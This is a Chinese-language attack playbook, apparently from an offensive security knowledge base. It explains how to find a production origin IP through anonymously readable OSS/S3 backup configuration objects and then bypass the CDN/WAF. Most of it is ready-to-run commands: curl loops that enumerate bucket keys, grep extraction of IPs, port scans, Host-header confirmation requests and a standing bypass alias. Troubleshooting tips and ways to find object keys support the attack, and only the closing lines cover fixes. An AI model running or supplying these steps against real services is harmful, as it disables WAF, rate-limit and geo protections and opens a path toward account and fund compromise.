# OSS 线路配置备份对象匿名可读 → 泄露生产裸源站 IP

> 与 KB #542 的分工：#542 讲「/line/line-url 匿名可读 → 泄露线路域全集」；
> 本条讲**备份对象键 /line/line-url-1 → 泄露直连 IP → 验证是生产裸源站**，
> 落地结果是 CDN/WAF 旁路入口。与 KB #94（TLS 证书 CN 反查源站）互补，本条不需要证书线索。

## 1. 漏洞形态

桶策略只放行对象读（`s3:GetObject` / `oss:GetObject`），关闭 ListBucket：
- `GET /?list-type=2` 或 `GET /?prefix=` → 403 AccessDenied（不可枚举）
- `GET /line/line-url` → 200 + 完整 JSON（线路域全集）
- **`GET /line/line-url-1`（备份对象）→ 200 + JSON，且线路地址是直连 IP**

备份对象的典型差异：运维为应急/切换保留了“直连源站”的线路版本，
把正式域名替换成 IP 反解域名（`https://<a-b-c-d>.sslip.io`、`xip.io`、`nip.io`），
甚至直接写 `http://<IP>:<port>`。这一条就等价于源站 IP 泄露。

## 2. 前置条件

- 桶允许**对象级**匿名 GetObject（ListBucket 与 PUT 通常仍是 403，不要因列举 403 就放弃）
- 知道桶域名 + 对象键（键名线索见第 6 节）
- 无需 AK / 签名 / Cookie / 账号

## 3. 请求与命令

### 3.1 主配置 + 备份对象一起枚举

```bash
BUCKET=<bucket>; REGION=<region>   # 如 oss-cn-hongkong / ap-southeast-1
for k in line-url line-url-1 line-url-2 line-url.json config/line.json config.json; do
  code=$(curl -sS --max-time 15 -o "out_$(echo $k | tr '/' '_').json" \
         -w '%{http_code} %{size_download}' \
         "https://$BUCKET.oss-$REGION.aliyuncs.com/line/$k")
  echo "$code  /line/$k"
  sleep 1
done
```

AWS S3 同构：`https://$BUCKET.s3.$REGION.amazonaws.com/line/$k`；
加速端点 `s3-accelerate` / `oss-accelerate` 权限一致，也要试。

判据：`200 + application/json + {"code":0,"data":[...]}`。

### 3.2 从 JSON 抽出直连 IP

```bash
# sslip.io / xip.io / nip.io 的子域即 IP（连字符换成点）
grep -ohE 'https?://([0-9]{1,3}-){3}[0-9]{1,3}\.(sslip|xip|nip)\.io' out_*.json | sort -u

# 兜底：把所有 URL 列出来人工看有没有裸 IP / 非正式域
grep -ohE '"(line|cs|financial|otc)Url"[[:space:]]*:[[:space:]]*"[^"]+"' out_*.json | sort -u
```

### 3.3 验证 IP 是对外提供 HTTP(S) 的真实源站

```bash
ORIGIN_IP=<a.b.c.d>
naabu -host $ORIGIN_IP -top-ports 1000      # 或 nmap -Pn -sT -p 80,443

# 证书是否就是该反解域名（Let's Encrypt 签给 sslip.io 子域是强信号）
echo | openssl s_client -connect $ORIGIN_IP:443 -servername $ORIGIN_IP 2>/dev/null \
  | openssl x509 -noout -subject -issuer
```

### 3.4 用 Host 头确认它是“生产”裸源站（关键一步）

```bash
# 方案 A：直接 IP + Host
curl -k -sS -D - -H 'Host: <TARGET_HOST>' "https://$ORIGIN_IP/<known-unauth-endpoint>"

# 方案 B：--resolve（保持 SNI/证书校验语义，推荐）
curl -k -sS -D - --resolve <TARGET_HOST>:443:$ORIGIN_IP \
  "https://<TARGET_HOST>/<known-unauth-endpoint>"
```

本案的 `<known-unauth-endpoint>` 为：
- `/pro/p/app/conf` → 200 `{"code":0,"msg":"success","data":{"google_download":"https://www.<TARGET_HOST>/...","notice_center":"..."}}`
- `/uc/p/gt/init` → 返回 geetest key

**与正式域名入口同接口的响应逐字段比对**（同一 geetest key、同一 banner 下载地址、
同一租户配置），一致才认定“生产裸源站”。不一致则可能只是测试环境/另一 vhost，
不要直接下结论。

### 3.5 后续固定走源站

```bash
C="curl -k -sS --resolve <TARGET_HOST>:443:$ORIGIN_IP"
$C https://<TARGET_HOST>/<api>            # 之后所有请求用这句，绕开 CDN/WAF
```

## 4. 判据表

| 观察 | 结论 |
|---|---|
| `GET /?list-type=2` 403 | 仅“不可列举”，**不能**否定对象可读 |
| `GET /line/line-url-1` 200 + JSON 且 URL 为 sslip.io/裸 IP | **命中：源站 IP 泄露** |
| 200 但 body 以 `<!DOCTYPE html>` 开头 | SPA/网关回落，非命中 |
| 200 但 body 是 `<Error><Code>…` | 多为 CDN 包装的错误，看 Code 定性质 |
| IP 80/443 开放 + 证书 CN=该反解域名 | 强信号：它是给该线路用的真实主机 |
| `Host: <正式域>` 打源站，返回与正式入口一致的业务配置/验证码 key | **确认生产裸源站，CDN/WAF 可旁路** |
| `Host: <正式域>` 打源站返回 404/默认站点/别的租户 | 只是同 IP 的其它 vhost，不能算命中 |

## 5. 常见失败原因

1. **本机 HTTP 代理按 Host 分流**，制造“打了源站其实是 CDN/中间层”的假象。
   所有源站确认请求必须 `--noproxy '*'`（参见 KB #28），并核对响应里的 `Server`/CDN 头。
2. **TLS 1.3 被重置**：部分源站只吃 TLS1.2，加 `--tlsv1.2 --tls-max 1.2`（KB #539 同款坑）。
3. **源站有 IP 白名单 / 只回本源站**：直连超时或 403 不代表泄露无效，换出口或经 CDN 边缘回源再试。
4. **拿到的 IP 是 CDN 边缘而非源站**：看证书 CN、看是否 80/443 都开放、看 Host 路由后是否返回源站特有条目
   （如 `Server: nginx`、业务 `{code,msg,data}`、内部路径可访问）。
5. **备份对象被删除/改名**：对象键有版本后缀（`-1`、`-2`、`-v2`、日期），逐个试；也可从前端旧版本 bundle 里找。
6. **响应 200 但内容为空/`null`**：对象已清空但 ACL 仍公开，不代表漏洞不存在，换键继续。

## 6. 对象键从哪来

1. 前端 SPA bundle / 旧版本缓存：`grep -oE '"/?line/[A-Za-z0-9._/-]+"'`、`lineUrl`、`line-url`；
2. APK / 小程序 assets、strings：`grep -a -E 'line-url|lineUrl|oss-cn|s3\.'`；
3. 未授权配置接口回显的桶域名 + 对象键；
4. 邮件模板、客服话术、旧下载链接里的 URL（取 path 即键）；
5. 同前缀变体猜测：`/line/line-url-1`、`/line/line-url-2`、`/line/config.json`、`/line/line.json`。

## 7. 危害与后续

- 直接获得绕过前置 CDN/WAF 的入口：WAF 规则、路径封禁、速率限制、地域封禁全部失效；
- 源站上按 Host 头可继续探其它租户/子域（同一台 nginx/网关常挂多个 vhost）；
- 与已知未授权接口组合（配置泄露、验证码初始化、找回密码链等）可直接放大到账号/资金面；
- 修复侧：桶策略拒绝匿名 GetObject，配置对象走短 TTL 预签名或鉴权 API 下发；
  源站只允许 CDN 回源段（IP 白名单 + mTLS/回源鉴权），不要把直连 IP 写进任何客户端配置。
